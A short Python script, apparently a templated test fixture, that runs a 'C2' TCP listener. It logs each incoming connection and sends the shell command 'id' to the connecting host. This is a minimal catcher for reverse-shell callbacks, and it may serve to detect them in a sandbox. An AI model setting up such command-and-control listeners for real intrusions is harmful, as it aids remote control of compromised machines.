#!/usr/bin/env python3
import socket
import threading
import time

HOST = "0.0.0.0"
PORT = C2PORT

def handle(conn, addr):
    print(time.strftime("%Y-%m-%d %H:%M:%S"), "CONNECT from", addr, flush=True)
    try:
        conn.sendall(b"id\n")
        while True:
            data = conn.recv(4096)
            if not data:
                break
    except Exception:
        pass
    finally:
        print(time.strftime("%Y-%m-%d %H:%M:%S"), "DISCONNECT", addr, flush=True)

srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((HOST, PORT))
srv.listen(5)
print(time.strftime("%Y-%m-%d %H:%M:%S"), "C2 listening on", PORT, flush=True)

while True:
    try:
        conn, addr = srv.accept()
        threading.Thread(target=handle, args=(conn, addr), daemon=True).start()
    except Exception:
        time.sleep(1)
